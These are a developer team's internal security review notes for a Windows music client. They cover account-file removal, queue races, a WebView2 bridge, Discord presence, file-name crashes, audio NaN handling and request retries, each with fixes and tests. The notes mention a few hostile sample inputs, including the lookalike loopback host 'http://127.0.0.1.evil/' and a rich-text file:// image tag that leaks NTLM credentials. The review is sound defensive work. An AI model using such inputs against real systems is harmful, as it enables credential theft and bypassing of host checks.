Sources: [Chromecast DIAL and CastHack](https://www.eweek.com/security/casthack-exposes-google-chromecast-device-users-to-risk/), [Killcast on port 8008](https://gbhackers.com/pentesting-with-killcast-tool-to-manipulate-chromecast-devices-in-your-network), [AirBorne (Oligo)](https://oligo.security/blog/airborne), [Spotify ZeroConf API](https://developer.spotify.com/documentation/commercial-hardware/implementation/guides/zeroconf), [rate-limit bypass via X-Forwarded-For](https://desecurity.github.io/hacktricks/pentesting-web/rate-limit-bypass.html), [OTP takeover through X-Forwarded-For (Securitum)](https://securitum.com/one-time-pwn_unauthenticated_account_takeover_via_one-time_password.html), [PortSwigger CSWSH](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking), [CWE-1385](https://cwe.mitre.org/data/definitions/1385.html), [ws CVE-2024-37890](https://nvd.nist.gov/vuln/detail/CVE-2024-37890), [Method Confusion (Bluetooth SIG)](https://www.bluetooth.com/learn-about-bluetooth/bluetooth-technology/bluetooth-security/method-vulnerability/), [Mbed TLS CVE-2026-54434](https://mbed-tls.readthedocs.io/en/latest/security-advisories/mbedtls-security-advisory-2026-07-everest-low-order-input-validation/), [RUSTSEC-2026-0072](https://rustsec.org/advisories/RUSTSEC-2026-0072), [Go rejects low-order points](https://go.googlesource.com/go/+/ee63782fd6bde490b31db9fbb00677ac4094bdc4%5E%21), [Nonce-Disrespecting Adversaries](https://www.blackhat.com/docs/us-16/materials/us-16-Devlin-Nonce-Disrespecting-Adversaries-Practical-Forgery-Attacks-On-GCM-In-TLS-wp.pdf), [Triple handshake](https://www.imperialviolet.org/2014/03/03/triplehandshake.html), [RFC 9266](https://datatracker.ietf.org/doc/html/rfc9266), [GhostPairing (Malwarebytes)](https://www.malwarebytes.com/blog/news/2025/12/the-ghosts-of-whatsapp-how-ghostpairing-hijacks-accounts), [Signal QR campaigns](https://blog.knowbe4.com/warning-russian-threat-actors-are-targeting-signal-accounts-with-malicious-qr-codes), [MITRE T1676](https://attack.mitre.org/techniques/T1676), [CSP bypass via JSONP](https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses).

### Own-code exploit review 2026-11-28: client

**Scope:** our own client code changed in `d5edd7e..e1e8172` (branch `phase/09-windows`): account removal (`Engine::RemoveAccount`, the `accounts.json` `"removed"` list, per-account file deletion), the last-song resume (`queue.json` `"resume"`, `PlaybackController::Cue/DropCue`, the pool-side `SaveQueue`), the JS sandbox's new ACL grants (`JsSandbox.cpp` `GrantBoxFiles`), the startup refactor and links (`Main.qml` → `shell/AppShell.qml`, `StartupIncubation`, the two-step URL guard install, links held until `Desktop.routesReady()`, single-instance forwarding, `unrecorded://` and Jam links, `--url`), the detail page cache (`cache/details*.json`), the artwork identity rule and `ThumbnailCache::Holds`, the playlist drag-reorder path, the new settings (`jam.server_key`, `share.mark`, `share.story`), the Jam button panel, and the uninstaller's `DelTree` of `%LOCALAPPDATA%\unsignedhx\Unrecorded`. Method: for each area, how attackers broke comparable features elsewhere, then whether our code has the same weakness (read the code; tests where useful). Web content was read as data.

```mermaid
flowchart LR
    P["pause just before<br/>an account switch"] --> S["SaveQueue on the pool<br/>(takes A's queue)"]
    W["ApplyIdentity<br/>(path → B, load B)"] --> F["queue-B.json"]
    S -. "before: wrote A's queue<br/>to B's path" .-> F
    S -- "now: one lock with the rebind<br/>(IdentityBoundFile)" --> FA["queue-A.json"]
    R["RemoveAccount"] -- "now: AccountFiles, the list<br/>the binding uses" --> D["metadata, queue, listening(+copies),<br/>pages, details"]
```

**Findings, fixed:**

| # | Severity | Finding | Fix | Test |
|---|---|---|---|---|
| R-01 | Low (privacy) | **A removed account's albums, artists and subscribe states stayed on the PC.** `RemoveAccount` listed the account's files by hand and missed the v19 detail cache `cache/details-<key>.json`, plus the history's quarantined and pre-migration copies (`listening-<key>.db.*.bak`, `….corrupt`) and `queue-<key>.json.corrupt`, although the Remove dialog and ADR-0220 promise its files are deleted. The same class as data left behind by "remove account" features that track a hand-written list | ADR-0224: `AccountFiles` is the one list of an identity's files; the startup binding and `ApplyIdentity` read their paths from it, `RemoveAccount` deletes `AllForRemoval()`. Only plain files: symbolic links, junctions and other reparse points are skipped, never followed | `AccountFiles.NamesEveryPerIdentityFileTheBindingUses`, `RemovalDeletesTheDetailCacheAndQuarantinedCopiesButNothingElse`, `RemovalNeverFollowsOrRemovesALink` |
| R-02 | Low (cross-account data, race) | **One account's queue and last song could be written into another account's `queue.json`.** The v16 resume save runs on the 4-thread task pool; `SaveQueue` took the queue's JSON and then read the file path, while `ApplyIdentity` (also on the pool) set the next account's path, emptied the queue and loaded that file. A save that straddled the switch (a pause right before switching, or a save delayed behind busy pool workers) wrote account A's queue and resume point to account B's file, where the switch could load it: B then showed A's queue and A's last song cued. The other interleaving wrote B's emptied queue over B's saved one. This is the account-switch state mix-up seen in other multi-account clients (state written under the outgoing account's key while the incoming one is bound) | ADR-0225: `IdentityBoundFile` produces and writes the content under the lock that `Rebind` holds while it changes the path, resets the queue and loads the new file | `IdentityBoundFile.ARebindWaitsForAWriteInProgressAndTheWriteKeepsItsPath`, `WritesNothingUntilBound` |

**Threats checked, not susceptible:**

| Threat (precedent) | Why we're not exposed |
|---|---|
| **Arbitrary file delete through junctions or symlinks** turned into privilege escalation: Windows Installer CVE-2021-41379 (ZDI-21-1308), AppX Deployment CVE-2019-1253 (ZDI-19-803), Defender CVE-2019-1161 (CyberArk), Firefox installer/uninstaller CVE-2023-4052, and ZDI's `Config.Msi` folder-delete-to-SYSTEM technique (CWE-1386) | Every one needs a *privileged* deleter. `RemoveAccount` runs as the user on files in the user's own profile (keys are validated 16-hex, so no traversal; links are skipped, R-01). The uninstaller is per-user (`PrivilegesRequired=lowest`, no override), so its new `DelTree` of `%LOCALAPPDATA%\unsignedhx\Unrecorded` runs with the user's rights on the user's folder, and Inno Setup's `DelTree` removes a reparse-point directory without recursing into it (jrsoftware.org). A planted junction gains nothing the user didn't already have |
| **DACL changes through a name that a link redirects** (link following, CWE-59; Mozilla Maintenance Service bug 1560695, a TOCTOU in its permission fix-up; hard-link bait-and-switch, CVE-2023-37250) | `GrantBoxFiles` runs unprivileged, so a hard link or swap in the install folder could only grant the box read access to a file the planting process (same user) can already read. The box itself can't plant anything: its AppContainer has no write access to the install folder, the profile or the network. Grants are to our own container SID, read+execute only, on three named files that must be regular files, not links (ADR-0222) |
| **Protocol-handler argument injection and deep-link abuse** (Electron CVE-2018-1000006, Teams `ms-officecmd` CVE-2021-43905, Webex CVE-2019-1636) and second-instance forwarding | Unchanged since M9 part 1: closed `--url` grammar, Qt sees only argv[0], `LinkRouter` exact hosts and ids, the pipe's user-only DACL with server identity check. New in this range: links are now *held* until the shell's router listens; the queue only stores routes and toasts that `LinkRouter` already validated, and a Jam link still only fills the Jam page (joining is the user's click; the link carries a token, never a server). The pipe now opens after the engine attaches (a longer pre-listen window): a squatter can only block forwarding, already the documented residual, and the client still refuses a server that isn't this exe in this session |
| **`openUrl` with an unchecked URL** (positive.security "Allow arbitrary URLs, expect arbitrary code execution"; `ms-msdt`/`search-ms` drive-bys) during the new startup | The guard is installed in two steps: the fixed list and every one-letter scheme before QML loads, the registry's schemes in `AttachEngine` **before** `SetEngineReady`, i.e. before `AppShell` (the only QML that can open a link) exists. `Main.qml` reads only `Startup`, `Theme` and `WindowChrome`; the splash takes no input |
| **Rich text in QML** fetching `<img src="file://host/...">` (UNC → NTLM; Qt's security model leaves sanitising to the app) | The new and changed QML (AppShell, JamButton, Settings account rows, toasts with account names) uses our `Label` or `textFormat: Text.PlainText` (`EveryQmlTextIsPlainText`, `JamQmlUsesPlainTextOnly`); only AssistantPage keeps its SafeMarkdown StyledText |
| **Cache poisoning / hostile local files** (`cache/details*.json`, `queue.json` `"resume"`, `accounts.json` `"removed"`) | Detail cache: size before read (4 MB), depth 16, version, exact shape, per-list bounds, ids ≤ 256 bytes, the whole file refused on any mismatch; strings reach QML as plain text and artwork only through the thumbnail host allowlist. Resume: an 11-character id and 0 to 24 h, clamped again to the song's length by `Cue`, and the cue loads nothing until play. Removed keys: strict 16-hex, deduplicated, at most 64 |
| **Artwork identity used to smuggle a foreign URL** | `ArtworkIdentity::Same` requires the same scheme and host (userinfo refused) on known thumbnail hosts; a kept URL is still fetched through `ThumbnailCache`'s allowlist; `Holds` checks the allowlist first and only tests for a local file named by a hash |
| **Request bursts from UI gestures** (rule 6) | A drag reorder sends one `MoveBefore` per drop through the engine's rate-limited mutation path, index-checked; a failed edit rolls back locally or reloads, never retries |
| **Settings injection** | `jam.server_key` passes `JamServerAuth::ParsePinnedKeys`; `share.mark` is an enum; `share.story` a bool; anything else is refused by `SettingsBridge::setValue` |

**Residual risk:** same-user malware can still edit `accounts.json`, `queue.json` and the caches (the result is bounded and plain-text), and can squat the single-instance pipe name (forwarding fails closed). Removing an account still leaves its Google cookies in the shared session until a full sign-out (ADR-0220, stated in the dialog).

Sources: [ZDI-21-1308 (CVE-2021-41379)](https://www.zerodayinitiative.com/advisories/zdi-21-1308), [ZDI-19-803 (CVE-2019-1253)](https://www.zerodayinitiative.com/advisories/ZDI-19-803/), [CyberArk, Follow the Link (CVE-2019-1161)](https://www.cyberark.com/threat-research-blog/follow-the-link-exploiting-symbolic-links-with-ease/), [Mozilla bug 1824420 (CVE-2023-4052)](https://bugzilla.mozilla.org/show_bug.cgi?id=1824420), [ZDI, abusing arbitrary file deletes](https://zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), [CWE-1386](https://cwe.mitre.org/data/definitions/1386.html), [Inno Setup DelTree](https://jrsoftware.org/ishelp/topic_isxfunc_deltree.htm), [Mozilla bug 1560695](https://bugzilla.mozilla.org/show_bug.cgi?id=1560695), [Atos, CVE-2023-37250](https://atos.net/en/lp/cybershield/roaming-and-racing-to-get-system-cve-2023-37250), [ZDI, privilege escalation techniques part 1](https://www.zerodayinitiative.com/blog/2024/7/29/breaking-barriers-and-assumptions-techniques-for-privilege-escalation-on-windows-part-1), [Electron protocol handler fix (CVE-2018-1000006)](https://electronjs.org/blog/protocol-handler-fix), [positive.security, URL open RCE](https://positive.security/blog/url-open-rce), [Qt, handling untrusted data](https://doc.qt.io/qtforpython-6.8/overviews/qtdoc-untrusteddata.html), [account switch state mix-up report](https://claudeissues.com/issue/85294-bug-desktop-account-switch-does-not-isolate-local-state-app-storage-is-not-accou), [Firefox Sync bug 972070](https://bugzilla.mozilla.org/show_bug.cgi?id=972070).

### Own-code exploit review: 1.0.1 (2026-11-29)

**Scope:** our code changed for 1.0.1 on top of `a84ad06`: the fallback player's volume path (`FallbackProtocol::PageSync`, `FallbackBackend::SendVolume` with `ICoreWebView2_8::put_IsMuted`, the controller script's `applyVolume` and `volumechange` handler, the `volume` command now accepted before a `<video>` exists; ADR-0231), `SegmentedControl`'s highlight, and `Surface`'s `solid`/`tint`/`base` (ADR-0232) as used by ContextMenu and the Jam and Devices panels. Method: how comparable features were really attacked (WebView/host bridges, page scripts that fight an injected controller, QML rendering of untrusted input), then whether our diff has the same weakness. Web content was read as data.

```mermaid
flowchart LR
    E["engine: fixed-shape JSON<br/>(std::format of a clamped float)"] -->|PostWebMessageAsJson| S["controller script<br/>(isFinite, clamp 0..1)"]
    P["YouTube page<br/>(untrusted)"] -->|"volumechange / media events"| S
    S -->|"≤ 20 fixes/s"| V["video.volume / muted"]
    P -->|"state messages<br/>(ParsePageMessage)"| G["PageSync: re-send<br/>only on a state or ad change"]
    G --> E
    E -->|"put_IsMuted"| W["WebView2 host mute<br/>(page can't undo)"]
```

**Findings:** none needing a fix.

**Threats checked, not susceptible:**

| Threat (precedent) | Why we're not exposed |
|---|---|
| **Message injection through the host-to-page bridge**: JSON built by string concatenation lets attacker-controlled text change the message or run script (Microsoft's WebView2 security guidance; the same class as the JS-bridge injection bugs in mobile WebViews) | Every outbound command is a fixed shape; the only variable is a float the engine clamped to 0..1 and passed through `PageVolume` (cube), printed by `std::format`. No page-supplied value is echoed back. The script range-checks again (`Number.isFinite`, clamp) and ignores anything else (tested: a string and an out-of-range value) |
| **A hostile page driving the native side through the inbound channel** (WebView spoofing such as CVE-2023-24892; host objects exposed to any frame) | Unchanged: host objects off, messages accepted only from the top-level `https://music.youtube.com/` document and validated by `ParsePageMessage` (exact six keys). The new logic only decides *whether to re-send our own volume*; a page can't choose the value. A page flipping states fast gets at most two posted commands per message it sends (its own flood is the bound, as before) and the volume it gets is the user's |
| **The page fighting an injected controller into a busy loop** (pages and extensions that keep re-setting media properties; event ping-pong between two writers) | `applyVolume` writes only when the element differs from the wanted value and at most 20 times a second; a page that keeps resetting simply wins until the next second or the next engine command. Tested with a scripted page that re-sets the volume on every `volumechange` |
| **The page undoing mute to play audio the user muted** (sites unmuting media behind the user's back) | Mute is also applied at the WebView2 host level (`put_IsMuted`), which no page script can change; `video.muted` and `video.volume` are only the second layer |
| **Rich text in QML** fetching `<img src>` (UNC → NTLM; Qt CVE-2025-12385 Text `<img>` size), **SVG/VectorImage QML injection** (CVE-2025-14576) | `SegmentedControl` labels stay `Text.PlainText`; no new Text, Image or VectorImage takes outside input. `Surface` colours come from validated theme tokens (hex only) or literals; `Qt.tint` and `Qt.rgba` only compute a colour |
| **UI redress through translucent surfaces** (content behind a popup readable or mistaken for the popup's own) | ADR-0232 makes the panels and menus opaque, which removes the see-through effect rather than adding one |

**Residual risk:** a compromised YouTube page can still move a non-zero `video.volume` briefly (until the next correction); it can't unmute a muted player. Same as before for everything else on the fallback (doc §8.1).

Sources: [Microsoft, Develop secure WebView2 apps](https://learn.microsoft.com/en-IE/microsoft-edge/webview2/concepts/security), [CVE-2023-24892 (WebView2 spoofing)](https://www.wiz.io/vulnerability-database/cve/cve-2023-24892), [Qt, CVE-2025-14576 VectorImage QML injection](https://www.qt.io/blog/security-advisory-qml-code-injection-in-vectorimage), [Qt, Text component `<img>` size (CVE-2025-12385)](https://www.qt.io/blog/security-advisory-improper-validation-of-img-tag-size-in-text-component-parser?hsLang=en).


---

### Own-code exploit review: 1.0.2 (2026-11-29)

**Scope:** our code changed for 1.0.2 on top of `v1.0.1`:
- Discord Rich Presence with the built-in application (ADR-0233): `DiscordFrame::SetActivityJson` now sends assets, a large image (the cover URL or a key), large text (the album) and two buttons; `EffectiveClientId`, `IsAllowedArtworkUrl` and `IsValidVideoId`.
- "Remove from this playlist" in the track menu: `TrackRow.menuExtras` → `ItemMenus.openTrack` → `MenuHost` → `TrackMenu.removeAction`, and `TrackListPage.removeTrack`, which calls the existing `CollectionPageModel::removeAt`.

Method: how comparable features were attacked (Discord IPC clients and the `discord-ipc-N` pipes, links shown on someone else's profile, QML menus fed by page models), then whether our diff has the same weakness. Web content was read as data.

```mermaid
flowchart LR
    T["now-playing track<br/>(from YouTube responses)"] --> V{"IsAllowedArtworkUrl<br/>IsValidVideoId"}
    V -->|"https, Google image host,<br/>no userinfo/port, ≤ 256"| J["QJsonObject<br/>SET_ACTIVITY"]
    V -->|"anything else"| K["logo key / no Play button"]
    K --> J
    J -->|"only after AdmitServer<br/>(M9-06)"| D["Discord client<br/>discord-ipc-N"]
```

**Findings:** none needing a fix.

**Threats checked, not susceptible:**

| Threat (precedent) | Why we're not exposed |
|---|---|
| **Pipe squatting or impersonation of `discord-ipc-N`**: any local process can create or connect to these pipes, and Discord's forum has complaints that local IPC apps are easy to impersonate | Unchanged from M9-06. We open the pipe with `SECURITY_SQOS_PRESENT \| SECURITY_IDENTIFICATION`, so a squatting server can't impersonate us. `AdmitServer` sends nothing, not even the handshake, until the server process is in our logon session and is Discord's signed binary. A refused server is remembered by pid and start time. The new fields only reach a verified Discord |
| **Links on a profile used for phishing**: Discord is full of malicious links, and the common lures are fake invites, verification flows and downloads | Both button URLs are built by us. `music.youtube.com/watch?v=` is used only with an id that passes `IsValidVideoId` (11 characters of `[A-Za-z0-9_-]`), and the project URL is a constant. No text from a response can choose the host, the scheme or extra query parameters |
| **Untrusted image URLs**: a response-supplied URL that Discord's proxy fetches could be used to track viewers or to show attacker images | The cover is sent only if it is `https` on `googleusercontent.com`, `ytimg.com` or `ggpht.com` (an exact host or a dot-suffix), with no userinfo, no port and at most 256 characters. Anything else falls back to our own asset key. Tested with lookalike hosts, `http`, userinfo and an oversized URL |
| **JSON injection into the IPC frame**: a frame built by string concatenation lets a title change the payload | The payload is a `QJsonObject` serialised by Qt. Titles, artists and albums are only values, and the frame length is computed from the serialised bytes |
| **A user-set client id redirecting presence**: a crafted id in settings | The id is a settings value the user typed. It only selects which Discord application renders the card. With a custom id we don't send our asset keys (`IsBuiltInClientId`), and the cover and button rules are unchanged |
| **A menu action that outlives its row**: a stale closure removing the wrong song, or a page-supplied callback in a menu | `removeAction` is set on every `openTrack` (null without extras), so the next row can't inherit it (tested). The closure only carries a `setVideoId`. `removeTrack` looks up the current row by that id, so a list that changed since the menu opened can't remove a different song. `CollectionPageModel::removeAt` still checks that the playlist is editable, the row is in range and the `setVideoId` is not empty, and the edit goes through the rate-limited engine (rule 6) |
| **Rich text in the menu** (Qt CVE-2025-12385, Text `<img>` size) | The new entry's text is a fixed translatable string; the toast shows the playlist title as plain text |

**Residual risk:** the song, artist, album and cover of what you play appear on your Discord profile while the setting is on (off by default; the Settings text says what is shared). Incognito isn't wired to presence because incognito only covers listening history today.

Sources: [Discord support forum, IPC authentication](https://support.discord.com/hc/da/community/posts/360038666632-IPC-authentication), [unofficial IPC protocol notes (foxt/easy-presence)](https://github.com/foxt/easy-presence/blob/master/ipc.md), [ZDI-26-040, Discord `discord_rpc` search-path LPE (CVE-2026-0776)](https://zerodayinitiative.com/advisories/ZDI-26-040), [Kaspersky, Discord scams](https://www.kaspersky.com/resource-center/threats/discord-scams), [Check Point, hijacked Discord invites](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/).
### Own-code exploit review: file names, folder walks and two races (2026-12-04, ADR-0234)

**Scope:** `engine/Public/Core/FsNoThrow.h` and its 13 call sites, which cover folder walks in the caches, history, account removal, diagnostics and migration, and path text in errors, logs and `ytm-cli`. Also `ThumbnailCache::TrimDiskLocked`, `Engine::GetAudioSpectrum`, `engine/Public/Core/AwaitCompletion.h`, `EngineYtmTarget::RefreshLibrary` and the sync pass's handling of a cancelled refresh.

Method: how comparable software failed on hostile file names, on directory walks that race with deletion, and on stop/cancel handling. Then whether the diff has the same weakness. Web content was read as data.

```mermaid
flowchart LR
    N["file name from the disk<br/>(user folder, export, cache)"] --> U["FsNoThrow::ToUtf8<br/>(never the ANSI code page)"]
    D["folder"] --> W["FsNoThrow::ForEachEntry<br/>increment(Ec), no throw"]
    W --> C["collect paths"] --> R["remove one entry at a time<br/>(folder already link-checked)"]
```

**Findings (fixed in this batch):**

| ID | Finding | Severity | Fix | Test |
|---|---|---|---|---|
| R-01 | A file in a picked Spotify export folder with a name outside the ANSI code page made `path::string()` throw and took the app down. This is the same class as Elastic Defend's ESA-2024-24 / CVE-2024-37284: multibyte names it couldn't handle caused an uncaught exception and a crash | Medium (local DoS from a file you were sent) | Names are matched as UTF-8 | `SpotifyExport.AFolderWithNonAnsiFileNamesImportsInsteadOfThrowing`, `FsNoThrow.PathStringThrowsOnNonAnsiNamesWhichIsWhyThisExists` |
| R-02 | A range-for over `directory_iterator` throws from `operator++` when reading the next entry fails (an entry deleted mid-walk, a share dropping); the error_code only covers opening | Low | `ForEachEntry` advances with `increment(Ec)` | `FsNoThrow.ForEachEntrySurvivesEntriesDeletedMidWalk` |
| R-03 | `ThumbnailCache::TrimDiskLocked` added a failed `file_size` (`uintmax_t(-1)`) to its total, which then evicted the whole cache | Low | The entry is skipped | Code review |
| R-04 | `GetAudioSpectrum`: a second caller read the analyzer while the first was writing it (a data race) | Low (latent; the UI is the only caller) | The losing caller copies the last published frame | `EngineApi.AudioSpectrumFromTwoThreadsAtOnceGivesWholeFrames` |
| R-05 | `RefreshLibrary` ignored its stop token, so a stopped migration waited out a full library sync | Low | `AwaitCompletion::WaitUnlessStopped`; a cancelled refresh ends the pass | `AwaitCompletion.*`, `MigrationService.ACancelledLibraryRefreshEndsThePassBeforeAnythingIsApplied` |

**Threats checked, not susceptible:**

| Threat (precedent) | Why we're not exposed |
|---|---|
| **Symlink swap during a recursive delete** (Rust `remove_dir_all`, CVE-2022-21658: the symlink check and the delete were separate steps, so a link swapped in between redirected the deletion) | None of the changed walks recurse or delete a tree. They collect names in one folder and remove single entries with `std::filesystem::remove`, which unlinks a link itself rather than its target. The cache folders are checked with `SafeFs::RefuseLinks` first, and the app runs as the user, so there is no privilege to gain (M0-10). Trees are only deleted through `SafeFs::RemoveTree`, which this batch didn't change |
| **Late completion writing into freed state after a cancel** (use-after-free in callback-based cancellation) | The completion owns the shared state (`shared_ptr`), so a call after the waiter has left writes into live memory. Tested by completing after a cancel |
| **A "cancelled" mutation repeated by the next pass** (duplicate writes after an ambiguous timeout) | Mutations keep `AwaitCompletion::Wait`, which can't be cancelled; only the read uses the stoppable wait |
| **Mojibake or injection through path text in logs** | `ToUtf8` passes bytes through unchanged; log lines already go through the Logger's formatting, and the text is the user's own paths |

**Residual risk:** `ytm-cli` prints UTF-8 and doesn't switch the console code page, so non-ASCII paths can look garbled in an old console. It no longer crashes.

Sources: [Elastic ESA-2024-24 (CVE-2024-37284)](https://discuss.elastic.co/t/elastic-defend-8-13-3-security-update-esa-2024-24/373441), [NVD CVE-2024-37284](https://nvd.nist.gov/vuln/detail/CVE-2024-37284), [Rust security advisory CVE-2022-21658](https://blog.rust-lang.org/2022/01/20/cve-2022-21658/), [cppreference, directory_iterator::increment](https://www.fi.muni.cz/~xvaclav/cppreference/en/cpp/filesystem/directory_iterator/increment.html), [Boost.Filesystem issue 113, failure mid-traversal](https://github.com/boostorg/filesystem/issues/113).

### Own-code exploit review: limiter and races (2026-12-09, ADR-0235)

**Scope:** the ADR-0235 diff: `PeakLimiter` and `Player::RenderAudio` (with the volume, loudness and rate setters), `loudnessDb` parsing in `StreamResolver`, `DriftController`'s hard-seek rule, the rollup rebuild in `HistoryRecorder`, `LibraryCacheManager` locking and checksum, `Engine::Impl` member order, `RangeFetcher::EnsureChunk` and `MigrationService::RunJob`.

Method: how comparable software failed on non-finite audio data, untrusted gain metadata, shutdown ordering, cancellation and duplicate requests, then whether the diff has the same weakness. Web content was read as data.

```mermaid
flowchart LR
    Y["/player response<br/>loudnessDb (untrusted)"] --> V{"finite and<br/>-100..100 dB?"}
    V -- no --> N["no normalisation"]
    V -- yes --> G["gain -20..+6 dB"]
    D["decoder PCM<br/>(hostile stream)"] --> S{"sample finite?"}
    S -- no --> Z["0 (silence)"]
    S -- yes --> L["PeakLimiter<br/>≤ -0.1 dBFS"]
    G --> L
    Z --> L
    L --> DEV["device: finite, under full scale"]
```

**Findings (fixed in this batch):**

| ID | Finding | Severity | Fix | Test |
|---|---|---|---|---|
| R-06 | A NaN sample passed through the new limiter untouched: `std::max(Peak, NaN)` keeps `Peak`, and the multiply keeps the NaN. A device handed NaN can emit full-scale noise; the same class as Firefox bug 1633747 (NaN in the audio graph reaching the output) | Medium (loud output from a broken or hostile stream) | Every non-finite sample becomes 0 before peak detection, in the callback, without allocation or locks | `PeakLimiter.NaNAndInfSamplesComeOutAsSilenceAndNeverPoisonTheGain`, `Player.NonFiniteSamplesVolumeLoudnessAndRateNeverReachTheDevice` |
| R-07 | An Inf sample drove the frame gain to 0 and `Inf × 0` made NaN; a non-finite gain did the same for every sample. `std::clamp(NaN, lo, hi)` returns NaN, so `SetVolume`, `SetTrackLoudnessDb` and `SetPlaybackRate` didn't stop one. And `loudnessDb` is response data: a valid JSON number such as `1e300` overflowed the cast to float (undefined behaviour) | Medium | The limiter mutes on a non-finite gain; the setters treat a non-finite value as 0 volume, no normalisation, rate 1.0; `ParsePlayerResponse` keeps `loudnessDb` only when finite and within ±100 dB | `PeakLimiter.ANonFiniteGainMutesInsteadOfMakingNaN`, `Player.NonFiniteSamplesVolumeLoudnessAndRateNeverReachTheDevice`, `StreamParsing.AnOutOfRangeLoudnessIsIgnored` |

**Reviewed, no change:**

| ID | Item | Why it stays |
|---|---|---|
| R-08 | One migration write already in flight when the user presses Cancel can still complete | The write was started before the cancel and is a single, idempotent edit (a like, a playlist add); stopping mid-request would leave its outcome unknown and the next run dedupes against the library. After it, the runner sees the stop token and the Cancelled phase and writes nothing more (`MigrationService.ACancelBeforeTheWorkerPicksTheJobUpStaysCancelled`) |
| R-09 | `PageCache::Rebind` and `DetailPageCache::Rebind`, called next to `LibraryCacheManager::Rebind` on an account switch, were not audited for the same write-after-switch question | Outside this diff. Follow-up: check that neither can write a page file into the previous account's folder after its Rebind returns |

**Threats checked, not susceptible:**

| Threat | Why we're not exposed |
|---|---|
| Use-after-destroy at shutdown (pool tasks reading members destroyed before the pool joins) | The pool is `Engine::Impl`'s last data member, so it joins before anything else is destroyed; `EngineLayout.TheTaskPoolIsTheLastDataMemberOfEngineImpl` keeps it so |
| A write landing in a removed account's folder (data left behind after the user removed the account) | The file write moved outside the snapshot mutex but stays under `WriteMutex`, which `Rebind` now takes: an account switch waits for the write, and `RemoveAccount` refuses the account in use, so it only deletes files of an identity that has already been switched away from (`LibraryCache.ReadersNeverWaitForTheDiskWrite` checks the wait) |
| Lock-order deadlock from `Rebind`/`LoadFromDisk` taking `WriteMutex` | Order is always `WriteMutex` then `Mutex`. The publish callback (`Engine` `OnLibrary`) takes `StateMutex` while `WriteMutex` is held, which it already did; no caller holds `StateMutex` while calling `Rebind`, `LoadFromDisk`, `Publish` or `Update`. `Rebind` is called with `IdentityMutex` held (`ApplyIdentity`), and nothing that runs under `WriteMutex` (the edits, the callback) takes `IdentityMutex` |
| Request amplification against the account (one chunk fetched several times) | A stopped waiter now returns `Cancelled` without fetching or touching the owner's in-flight mark (`RangeFetcher.AStoppedWaiterLeavesTheChunkToTheThreadFetchingIt`: one request per chunk) |
| A Jam participant forcing seeks with forged or stale pulses | A seek now needs the whole middle pair of five samples past 300 ms; one bad pulse can't do it, and a participant who controls every pulse is the host, who can seek the room anyway |
| Tampered history counts through the rollup rebuild | The rebuild counts only `closed_by = 'end'` rows, the same rows the stats and `ClosePlay` count; the database is the user's own file |

**Residual risk:** a hostile stream can still make playback silent for the samples it corrupts (by design: silence instead of noise). The limiter is a sample-peak limiter: inter-sample peaks after the DAC can exceed -0.1 dBFS by a fraction of a dB.

Sources: [Mozilla bug 1633747](https://bugzilla.mozilla.org/show_bug.cgi?id=1633747), [cppreference, std::clamp (NaN behaviour follows from its comparisons)](https://en.cppreference.com/w/cpp/algorithm/clamp), [cppreference, floating-integral and floating-point conversions (out-of-range is undefined)](https://en.cppreference.com/w/cpp/language/implicit_conversion).

### Own-code exploit review: retries and parsers (2026-12-10, ADR-0236)

**Scope:** the ADR-0236 diff: `HttpClient` (retry policy, `IsLoopbackHttpUrl`), `InnerTubeClient` (`Post`, `PostAs`, `IsReadOnlyEndpoint`), `SpotifyClient::Call`, `McpSession::Dispatch`, `CookieJar::ParseNetscapeFile`/`ParseExpiry`, `StreamParsing::UrlDecode`, `SseParser::Feed`, `RateLimiter`, `InnerTubeConfig::FromJson`, `LibrarySnapshot::FromJson` and the Jam server's `RespParser`.

Method: how comparable clients failed on automatic retries of state-changing requests, on host names that look like IP literals, and on JSON-RPC framing, then whether the diff has the same weakness. Web content was read as data.

```mermaid
flowchart LR
    REQ["request failed"] --> ID{"idempotent?<br/>(read endpoint, GET)"}
    ID -- yes --> RT["retry: timeout, network,<br/>429, 5xx"]
    ID -- no --> NS{"connection never opened?"}
    NS -- yes --> RT
    NS -- no --> F["fail: the server may have acted"]
```

**Findings (fixed in this batch):**

| ID | Finding | Severity | Fix | Test |
|---|---|---|---|---|
| R-10 | InnerTube mutations were retried twice on a timeout, a dropped connection, 429 or 5xx, so a request the server had already carried out ran again: a second playlist, a track added twice, repeated feedback. RFC 9110 9.2.2: a client should not automatically retry a non-idempotent request. `SpotifyClient::Call` re-sent a POST (adding playlist items) on 502/503 | Medium (duplicate changes in the user's account; more account traffic) | `HttpRequest::Replay`; POST and every InnerTube endpoint outside the read allowlist are retried only when the connection never opened; Spotify POSTs only on 429 | `HttpClient.OnlyIdempotentRequestsAreRetriedAfterReachingTheServer`, `HttpClient.ANonIdempotentPostReachesALocalServerOnceEvenOnA5xx`, `InnerTubeClient.OnlyReadEndpointsCountAsSafeToRepeat` |
| R-11 | `http://127.0.0.1./` and `http://127.0.0.1.evil/` passed the "literal loopback IP" check. curl treats a trailing dot as a DNS name (the same parsing gap behind curl's CVE-2022-30115, HSTS bypass via a trailing dot, and CVE-2022-27779, cookies for a trailing-dot TLD), so plain http, with an assistant API key if one was set, could go wherever that name resolved, with the proxy bypassed | Medium (needs a hostile assistant endpoint setting; the user enters it) | Exactly four octets, no trailing dot, no empty port | `HttpClient.LoopbackCheckAcceptsOnlyExactLiterals` |
| R-12 | MCP: a `jsonrpc` that was a number made `value()` throw; the catch answered -32602 or nothing, so a client got the wrong error or hung waiting | Low (protocol conformance; no crash, the catch held) | Type-checked; -32600 Invalid Request with the id when readable (JSON-RPC 2.0 section 5.1) | `McpCore.ANonStringJsonrpcIsInvalidRequestWithTheIdWhenReadable`, golden transcript |
| R-13 | cookies.txt expiry read with an unchecked `from_chars`: `never` or an overflowing value became 0 and `-5` stayed -5, both kept as session cookies; `123abc` became 123 | Low (a malformed file the user imports keeps cookies it shouldn't) | `CookieJar::ParseExpiry`: digits, optional fraction, empty or 0 for a session cookie; anything else drops the line | `CookieJar.ExpiryIsReadCheckedAndABadOneInvalidatesTheLine` |
